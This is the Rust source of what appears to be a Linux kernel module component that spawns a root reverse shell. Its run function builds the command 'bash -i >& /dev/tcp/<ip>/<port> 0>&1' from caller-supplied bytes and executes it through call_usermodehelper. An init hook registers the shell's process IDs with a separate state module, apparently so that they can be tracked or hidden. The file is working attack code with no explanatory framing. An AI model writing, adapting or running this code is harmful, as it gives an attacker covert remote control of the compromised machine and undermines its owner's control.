// SPDX-License-Identifier: GPL-2.0

use core::ffi::{c_char, c_int, c_void};
use core::ptr;

use kernel::prelude::*;

use crate::raw::{
    __kmalloc, call_usermodehelper_exec, call_usermodehelper_setup, cred, kfree,
    subprocess_info,
};
use crate::state;

const GFP_ATOMIC: u32 = 0x820;
const UMH_NO_WAIT: c_int = 0;
const DEFAULT_PORT: u16 = 8081;
const BLOCK_SIZE: usize = 512;
const STR_START: usize = 64;

unsafe extern "C" fn on_init(_info: *mut subprocess_info, _new: *mut cred) -> c_int {
    let task = kernel::current!();
    state::add(task.pid() as usize);
    state::add(task.group_leader().pid() as usize);
    0
}

unsafe extern "C" fn cleanup(info: *mut subprocess_info) {
    unsafe {
        let data = (*info).data;
        if !data.is_null() {
            kfree(data);
        }
    }
}

unsafe fn put(block: *mut u8, off: &mut usize, bytes: &[u8]) -> *mut c_char {
    let dst = unsafe { block.add(*off) };
    unsafe { ptr::copy_nonoverlapping(bytes.as_ptr(), dst, bytes.len()) };
    *off += bytes.len();
    dst as *mut c_char
}

unsafe fn put_byte(block: *mut u8, off: &mut usize, b: u8) -> *mut c_char {
    let dst = unsafe { block.add(*off) };
    unsafe { *dst = b };
    *off += 1;
    dst as *mut c_char
}

unsafe fn put_dec(block: *mut u8, off: &mut usize, mut v: u32) {
    let mut buf = [0u8; 10];
    let mut n = 0usize;
    loop {
        buf[n] = b'0' + (v % 10) as u8;
        n += 1;
        v /= 10;
        if v == 0 {
            break;
        }
    }
    while n > 0 {
        n -= 1;
        unsafe { put_byte(block, off, buf[n]) };
    }
}

pub fn run(data: &[u8]) -> Result<()> {
    if data.len() < 4 {
        return Err(EINVAL);
    }
    let ip = [data[0], data[1], data[2], data[3]];
    let port = if data.len() >= 6 {
        u16::from_be_bytes([data[4], data[5]])
    } else {
        DEFAULT_PORT
    };

    unsafe {
        let block = __kmalloc(BLOCK_SIZE, GFP_ATOMIC) as *mut u8;
        if block.is_null() {
            return Err(ENOMEM);
        }
        let argv = block as *mut *mut c_char;
        let envp = block.add(32) as *mut *mut c_char;

        let mut off = STR_START;
        let path = put(block, &mut off, b"/bin/bash\0");
        let arg_c = put(block, &mut off, b"-c\0");
        let env_home = put(block, &mut off, b"HOME=/\0");
        let env_path = put(block, &mut off, b"PATH=/sbin:/bin:/usr/sbin:/usr/bin\0");

        let cmd_off = off;
        put(block, &mut off, b"bash -i >& /dev/tcp/");
        put_dec(block, &mut off, ip[0] as u32);
        put_byte(block, &mut off, b'.');
        put_dec(block, &mut off, ip[1] as u32);
        put_byte(block, &mut off, b'.');
        put_dec(block, &mut off, ip[2] as u32);
        put_byte(block, &mut off, b'.');
        put_dec(block, &mut off, ip[3] as u32);
        put_byte(block, &mut off, b'/');
        put_dec(block, &mut off, port as u32);
        put(block, &mut off, b" 0>&1\0");
        let cmd = block.add(cmd_off) as *mut c_char;

        *argv.add(0) = path;
        *argv.add(1) = arg_c;
        *argv.add(2) = cmd;
        *argv.add(3) = ptr::null_mut();

        *envp.add(0) = env_home;
        *envp.add(1) = env_path;
        *envp.add(2) = ptr::null_mut();

        let info = call_usermodehelper_setup(
            path,
            argv,
            envp,
            GFP_ATOMIC,
            Some(on_init),
            Some(cleanup),
            block as *mut c_void,
        );
        if info.is_null() {
            kfree(block as *const c_void);
            return Err(ENOMEM);
        }
        let r = call_usermodehelper_exec(info, UMH_NO_WAIT);
        if r != 0 {
            return Err(Error::from_errno(r));
        }
    }
    Ok(())
}
